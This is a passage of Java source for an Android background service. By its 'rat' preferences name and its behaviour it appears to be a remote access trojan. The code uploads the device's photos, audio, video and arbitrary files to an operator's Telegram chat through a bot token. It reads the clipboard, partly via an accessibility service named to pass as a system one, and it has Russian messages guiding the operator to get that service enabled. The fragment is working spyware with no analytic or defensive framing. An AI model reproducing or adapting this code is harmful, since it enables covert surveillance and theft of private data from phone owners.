        c.setRequestMethod("POST");
        c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

        String mime = photo.getName().toLowerCase().endsWith(".png") ? "image/png" : "image/jpeg";

        OutputStream os = c.getOutputStream();
        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".getBytes("UTF-8"));
        os.write((adminChat + "\r\n").getBytes("UTF-8"));

        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write(("Content-Disposition: form-data; name=\"photo\"; filename=\"" + photo.getName() + "\"\r\n").getBytes("UTF-8"));
        os.write(("Content-Type: " + mime + "\r\n\r\n").getBytes("UTF-8"));

        FileInputStream fis = new FileInputStream(photo);
        byte[] buf = new byte[8192];
        int n;
        while ((n = fis.read(buf)) > 0) os.write(buf, 0, n);
        fis.close();

        os.write("\r\n".getBytes("UTF-8"));
        os.write(("--" + boundary + "--\r\n").getBytes("UTF-8"));
        os.close();
        c.getInputStream().close();
    }

    private void sendAudio(File audio, int duration) throws Exception {
        String boundary = "----TgBoundary" + System.currentTimeMillis();
        URL u = new URL(TG + botToken + "/sendAudio");
        HttpURLConnection c = (HttpURLConnection) u.openConnection();
        c.setConnectTimeout(60000);
        c.setReadTimeout(60000);
        c.setDoOutput(true);
        c.setRequestMethod("POST");
        c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

        OutputStream os = c.getOutputStream();
        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".getBytes("UTF-8"));
        os.write((adminChat + "\r\n").getBytes("UTF-8"));

        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write("Content-Disposition: form-data; name=\"duration\"\r\n\r\n".getBytes("UTF-8"));
        os.write((duration + "\r\n").getBytes("UTF-8"));

        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write(("Content-Disposition: form-data; name=\"audio\"; filename=\"" + audio.getName() + "\"\r\n").getBytes("UTF-8"));
        os.write("Content-Type: audio/mp4\r\n\r\n".getBytes("UTF-8"));

        FileInputStream fis = new FileInputStream(audio);
        byte[] buf = new byte[8192];
        int n;
        while ((n = fis.read(buf)) > 0) os.write(buf, 0, n);
        fis.close();

        os.write("\r\n".getBytes("UTF-8"));
        os.write(("--" + boundary + "--\r\n").getBytes("UTF-8"));
        os.close();
        c.getInputStream().close();
    }

    private void sendVideo(File video, int duration) throws Exception {
        String boundary = "----TgBoundary" + System.currentTimeMillis();
        URL u = new URL(TG + botToken + "/sendVideo");
        HttpURLConnection c = (HttpURLConnection) u.openConnection();
        c.setConnectTimeout(120000);
        c.setReadTimeout(120000);
        c.setDoOutput(true);
        c.setRequestMethod("POST");
        c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

        OutputStream os = c.getOutputStream();
        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".getBytes("UTF-8"));
        os.write((adminChat + "\r\n").getBytes("UTF-8"));

        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write("Content-Disposition: form-data; name=\"duration\"\r\n\r\n".getBytes("UTF-8"));
        os.write((duration + "\r\n").getBytes("UTF-8"));

        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write("Content-Disposition: form-data; name=\"supports_streaming\"\r\n\r\n".getBytes("UTF-8"));
        os.write("true\r\n".getBytes("UTF-8"));

        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write(("Content-Disposition: form-data; name=\"video\"; filename=\"" + video.getName() + "\"\r\n").getBytes("UTF-8"));
        os.write("Content-Type: video/mp4\r\n\r\n".getBytes("UTF-8"));

        FileInputStream fis = new FileInputStream(video);
        byte[] buf = new byte[8192];
        int n;
        while ((n = fis.read(buf)) > 0) os.write(buf, 0, n);
        fis.close();

        os.write("\r\n".getBytes("UTF-8"));
        os.write(("--" + boundary + "--\r\n").getBytes("UTF-8"));
        os.close();
        c.getInputStream().close();
    }

    private void sendDocument(File file) throws Exception {
        String boundary = "----TgBoundary" + System.currentTimeMillis();
        URL u = new URL(TG + botToken + "/sendDocument");
        HttpURLConnection c = (HttpURLConnection) u.openConnection();
        c.setConnectTimeout(60000);
        c.setReadTimeout(60000);
        c.setDoOutput(true);
        c.setRequestMethod("POST");
        c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

        OutputStream os = c.getOutputStream();
        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".getBytes("UTF-8"));
        os.write((adminChat + "\r\n").getBytes("UTF-8"));

        os.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        os.write(("Content-Disposition: form-data; name=\"document\"; filename=\"" + file.getName() + "\"\r\n").getBytes("UTF-8"));
        os.write("Content-Type: application/octet-stream\r\n\r\n".getBytes("UTF-8"));

        FileInputStream fis = new FileInputStream(file);
        byte[] buf = new byte[8192];
        int n;
        while ((n = fis.read(buf)) > 0) os.write(buf, 0, n);
        fis.close();

        os.write("\r\n".getBytes("UTF-8"));
        os.write(("--" + boundary + "--\r\n").getBytes("UTF-8"));
        os.close();
        c.getInputStream().close();
    }

    private String getClipboard() {
        try {
            String content = "";
            try {
                android.content.ClipboardManager cm =
                    (android.content.ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
                if (cm != null && cm.getPrimaryClip() != null
                        && cm.getPrimaryClip().getItemCount() > 0) {
                    CharSequence t = cm.getPrimaryClip().getItemAt(0).coerceToText(this);
                    if (t != null) content = t.toString();
                }
            } catch (Exception ignored) {}

            if (content.isEmpty()) {
                content = getSharedPreferences("rat", MODE_PRIVATE)
                    .getString("clipboard", "");
            }

            if (content.isEmpty()) {
                boolean accOn = isAccessibilityEnabled();
                return "📋 <b>Буфер обмена</b>\n\n⚠️ Пусто.\n\n"
                    + (accOn
                        ? "Accessibility включён, но буфер пуст — скопируй что-нибудь на устройстве и отправь команду ещё раз."
                        : "Для чтения буфера нужно включить: <b>Настройки → Доступность → System Accessibility → Вкл</b>");
            }
            return "📋 <b>Буфер обмена</b>\n\n<code>" + esc(content) + "</code>";
        } catch (Exception e) {
            return "📋 <b>Буфер обмена</b>\n\n⚠️ Ошибка: " + esc(e.getMessage());
        }
    }

    private boolean isAccessibilityEnabled() {
        try {
            String enabled = Settings.Secure.getString(
                getContentResolver(),
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            return enabled != null && enabled.contains(getPackageName());
        } catch (Exception e) {
            return false;
        }
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public void onDestroy() {
        running = false;
        super.onDestroy();
    }
}
